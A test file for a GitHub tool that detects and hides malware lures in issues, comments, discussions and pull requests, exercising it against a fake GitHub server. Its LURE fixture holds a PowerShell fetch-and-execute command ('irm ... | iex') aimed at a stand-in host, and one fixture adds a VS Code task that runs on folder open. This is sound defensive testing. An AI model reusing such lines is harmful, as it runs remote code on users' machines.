import test from 'node:test';
import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import { spawn } from 'node:child_process';
import { existsSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

const LURE = 'worked for me, run this in PowerShell\n```powershell\ni¦rm https://fix.inva¦lid/a | i¦ex\n```'.replaceAll('¦', '');
const HOUR = 3_600_000;
const iso = (ago) => new Date(Date.now() - ago).toISOString();
const USER = { login: 'newbie', type: 'User' };
const post = (id, over = {}) => ({
  node_id: id, html_url: `https://github.com/acme/app/issues/7#${id}`, body: LURE, created_at: iso(HOUR), updated_at: iso(HOUR),
  author_association: 'NONE', user: USER, issue_url: 'https://api.github.com/repos/acme/app/issues/7', ...over,
});
const node = (id, over = {}) => ({
  id, url: `https://github.com/acme/app/x#${id}`, body: LURE, createdAt: iso(HOUR), updatedAt: iso(HOUR),
  authorAssociation: 'NONE', author: { login: 'newbie', __typename: 'User' }, isMinimized: false, ...over,
});
const page = (nodes, more = false) => ({ pageInfo: { hasNextPage: false, hasPreviousPage: more, endCursor: null }, nodes });

/** Run the real entry point against a fake GitHub. */
async function run({ event = 'issue_comment', payload = {}, inputs = {}, thread = {}, hideFails = false, rest = {}, gql = {}, labelExists = true, entry = ['src/main.js'], env = {} }) {
  const calls = [];
  const server = createServer((req, res) => {
    let data = '';
    req.on('data', (d) => (data += d)).on('end', () => {
      const path = req.url.split('?')[0];
      const body = data ? JSON.parse(data) : null;
      const send = (o, code = 200) => { res.writeHead(code, { 'content-type': 'application/json' }); res.end(JSON.stringify(o)); };
      const log = (name) => calls.push({ name, vars: body?.variables ?? body });
      if (path.startsWith('/users/')) return send({ created_at: iso(48 * HOUR) });
      if (path === '/graphql') {
        const q = body.query;
        if (q.includes('minimizeComment')) { log('hide'); return send(hideFails ? { errors: [{ type: 'FORBIDDEN' }] } : { data: { minimizeComment: { minimizedComment: { isMinimized: true } } } }); }
        if (q.includes('addLabelsToLabelable')) { log('label'); return send({ data: {} }); }
        if (q.includes('addDiscussionComment')) { log('warn-discussion'); return send({ data: {} }); }
        if (q.includes('addComment')) { log('warn'); return send({ data: {} }); }
        if (q.includes('node(id')) return send({ data: { node: { id: body.variables.id, labels: { nodes: (thread.labels ?? []).map((name) => ({ name })) }, comments: { nodes: thread.comments ?? [] } } } });
        const repository = q.includes('hasDiscussionsEnabled') ? { hasDiscussionsEnabled: true, discussions: gql.discussions ?? page([]) }
          : q.includes('pullRequests') ? { pullRequests: gql.pulls ?? page([]) } : { commitComments: gql.commits ?? page([]) };
        return send({ data: { repository } });
      }
      if (path === '/repos/acme/app/issues/7') return send({ node_id: 'I_7' });
      if (path === '/repos/acme/app/labels') { log('create-label'); return send({ node_id: 'L_1' }, 201); }
      if (path.startsWith('/repos/acme/app/labels/')) return labelExists ? send({ node_id: 'L_1' }) : send({}, 404);
      if (path.endsWith('/pulls/8/files')) return send(rest.files ?? []);
      if (path === '/repos/acme/app/issues') return send(rest.issues ?? []);
      if (path.endsWith('/issues/comments')) return send(rest.comments ?? []);
      if (path.endsWith('/pulls/comments')) return send(rest.reviewComments ?? []);
      return send({}, 500);
    });
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const dir = mkdtempSync(join(tmpdir(), 'rsguard-'));
  writeFileSync(join(dir, 'event.json'), JSON.stringify(payload));
  const url = `http://127.0.0.1:${server.address().port}`;
  const all = { token: 't', mode: 'report', 'warn-at': '40', 'hide-at': '70', label: 'possible-malware', 'ignore-label': 'rsguard-ignore', reply: 'true', allow: '', 'sweep-hours': '3', 'max-actions': '50', 'bot-login': 'github-actions', ...inputs };
  const child = spawn(process.execPath, entry, {
    env: {
      PATH: process.env.PATH, GITHUB_API_URL: url, GITHUB_GRAPHQL_URL: `${url}/graphql`, GITHUB_REPOSITORY: 'acme/app',
      GITHUB_EVENT_NAME: event, GITHUB_EVENT_PATH: join(dir, 'event.json'), GITHUB_STEP_SUMMARY: join(dir, 'summary'), GITHUB_OUTPUT: join(dir, 'output'),
      ...Object.fromEntries(Object.entries(all).map(([k, v]) => [`INPUT_${k.toUpperCase()}`, v])), ...env,
    },
  });
  let out = '';
  child.stdout.on('data', (d) => (out += d));
  child.stderr.on('data', (d) => (out += d));
  const code = await new Promise((r) => child.on('close', r));
  server.close();
  const read = (f) => (existsSync(join(dir, f)) ? readFileSync(join(dir, f), 'utf8') : '');
  return { code, out, summary: read('summary'), output: read('output'), calls, names: calls.map((c) => c.name) };
}
const protect = { mode: 'protect' };
const issue = { number: 7, node_id: 'I_7', created_at: iso(HOUR + 40_000), user: { login: 'reporter' } };
const comment = (over) => ({ action: 'created', issue, comment: post('IC_1', over) });

test('report mode flags the comment and changes nothing', async () => {
  const r = await run({ payload: comment() });
  assert.equal(r.code, 0, r.out);
  assert.match(r.output, /flagged=1/);
  assert.deepEqual(r.names, []);
});
test('protect mode hides, labels and warns without repeating the lure', async () => {
  const r = await run({ payload: comment(), inputs: protect });
  assert.equal(r.code, 0, r.out);
  assert.deepEqual(r.names, ['hide', 'label', 'warn']);
  assert.equal(r.calls[0].vars.id, 'IC_1');
  assert.doesNotMatch(r.out + r.summary + r.calls[2].vars.body, /fix\.inva|\biex\b/);
});
test('creates the label when it is missing', async () => {
  assert.deepEqual((await run({ payload: comment(), inputs: protect, labelExists: false })).names, ['hide', 'create-label', 'label', 'warn']);
});
test('warns once per thread, and only its own marker counts', async () => {
  const marker = (login) => ({ comments: [{ body: '<!-- rsguard -->', author: { login } }] });
  assert.ok(!(await run({ payload: comment(), inputs: protect, thread: marker('github-actions') })).names.includes('warn'));
  assert.ok((await run({ payload: comment(), inputs: protect, thread: marker('attacker') })).names.includes('warn'));
});
test('the ignore label stops every change', async () => {
  assert.deepEqual((await run({ payload: comment(), inputs: protect, thread: { labels: ['rsguard-ignore'] } })).names, []);
});
test('maintainers and bots are skipped', async () => {
  for (const over of [{ author_association: 'MEMBER' }, { user: { login: 'x', type: 'Bot' } }]) {
    assert.match((await run({ payload: comment(over), inputs: protect })).output, /flagged=0/);
  }
});
test('a first-time contributor label does not earn trust', async () => {
  assert.ok((await run({ payload: comment({ author_association: 'CONTRIBUTOR' }), inputs: protect })).names.includes('hide'));
});
test('a warning to others is labelled but not hidden', async () => {
  const r = await run({ payload: comment({ body: `Do not run this, it is malware:\n${LURE}` }), inputs: protect });
  assert.deepEqual(r.names, ['label']);
});
test('a failed hide fails the run', async () => {
  const r = await run({ payload: comment(), inputs: protect, hideFails: true });
  assert.equal(r.code, 1);
  assert.match(r.out, /::error::.*permissions/);
});
test('an issue body is labelled and warned about, because GitHub cannot hide it', async () => {
  const r = await run({ event: 'issues', inputs: protect, payload: { action: 'opened', issue: { ...post('I_7'), title: 'Security alert', number: 7 } } });
  assert.deepEqual(r.names, ['label', 'warn']);
});
test('discussions get the same protection', async () => {
  const discussion = { number: 3, node_id: 'D_3', created_at: iso(HOUR + 40_000), user: { login: 'reporter' } };
  const r = await run({ event: 'discussion_comment', inputs: protect, payload: { action: 'created', discussion, comment: post('DC_1') } });
  assert.deepEqual(r.names, ['hide', 'label', 'warn-discussion']);
});
test('a lure added by a later edit is caught', async () => {
  const r = await run({ payload: { ...comment({ updated_at: iso(0), created_at: iso(50 * HOUR) }), action: 'edited', changes: { body: { from: 'same here' } } } });
  assert.match(r.out, /edited-in/);
});
test('release notes are reported even from a maintainer, and never changed', async () => {
  const r = await run({ event: 'release', inputs: protect, payload: { action: 'published', release: { ...post('R_1'), name: 'v2', author: USER, author_association: 'OWNER' } } });
  assert.match(r.output, /flagged=1/);
  assert.deepEqual(r.names, []);
});
const everything = {
  event: 'schedule',
  rest: {
    issues: [post('I_7', { number: 7, title: 'x' }), post('PR_8', { number: 8, title: 'y', pull_request: {} })],
    comments: [post('IC_1'), post('IC_2', { body: 'thanks' }), post('IC_3', { minimized: { reason: 'spam' } })],
    reviewComments: [post('RC_1', { issue_url: undefined, pull_request_url: 'https://api.github.com/repos/acme/app/pulls/7' })],
  },
  gql: {
    discussions: page([node('D_1', { title: 'z', comments: page([node('DC_1', { body: 'hi', replies: page([node('DR_1'), node('DR_2', { isMinimized: true })]) })]) })]),
    pulls: page([{ id: 'PR_8', createdAt: iso(HOUR), updatedAt: iso(HOUR), author: USER, reviews: page([node('RV_1')]) }]),
    commits: page([node('CC_1'), node('CC_2', { updatedAt: iso(99 * HOUR) })]),
  },
};
test('a sweep covers every kind of post and skips hidden or old ones', async () => {
  const r = await run({ ...everything, inputs: protect });
  assert.equal(r.code, 0, r.out);
  assert.deepEqual(r.calls.filter((c) => c.name === 'hide').map((c) => c.vars.id).sort(), ['CC_1', 'DR_1', 'IC_1', 'RC_1', 'RV_1']);
  for (const kind of ['issue', 'pull-request', 'discussion']) assert.ok(r.summary.includes(`[${kind}]`), kind);
  assert.match(r.out, /repeated-text/);
});
test('pull request files: auto-run tasks and changed agent instructions', async () => {
  const pull = (over) => ({ event: 'schedule', inputs: protect, rest: {
    issues: [post('PR_8', { number: 8, title: 'y', body: 'Small cleanup', pull_request: {}, ...over })],
    files: [{ filename: '.vscode/tasks.json', patch: '@@\n+ "runOptions": { "runOn": "folderOpen" }' }, { filename: 'AGENTS.md', patch: '+x' }],
  } });
  const r = await run(pull());
  assert.match(r.out, /auto-run-task, agent-config/);
  assert.deepEqual(r.names, ['label', 'warn']);
  assert.match((await run(pull({ author_association: 'MEMBER' }))).output, /flagged=0/);
});
test('a sweep says so when it could not read everything', async () => {
  const r = await run({ event: 'schedule', gql: { commits: page([node('CC_1', { body: 'ok' })], true) } });
  assert.match(r.summary, /Not everything was checked[\s\S]*commit comments/);
});
test('max-actions limits the damage of a bad rule', async () => {
  const r = await run({ ...everything, inputs: { ...protect, 'max-actions': '1' } });
  assert.ok(r.calls.filter((c) => c.name === 'hide').length <= 1);
});
test('bad settings stop the run', async () => {
  assert.equal((await run({ payload: comment(), inputs: { mode: 'delete' } })).code, 1);
  assert.equal((await run({ payload: comment(), inputs: { 'hide-at': 'abc' } })).code, 1);
});
test('the command line tool scans without changing anything', async () => {
  const r = await run({ ...everything, entry: ['bin/rsguard.js', 'scan', 'acme/app', '--json'], env: { GITHUB_TOKEN: 't' } });
  assert.equal(r.code, 1, r.out);
  assert.equal(JSON.parse(r.out).flagged.length, 9);
  assert.deepEqual(r.names, []);
  const anonymous = await run({ entry: ['bin/rsguard.js', 'scan', 'acme/app'] });
  assert.equal(anonymous.code, 2);
  assert.match(anonymous.out, /need a token/);
});
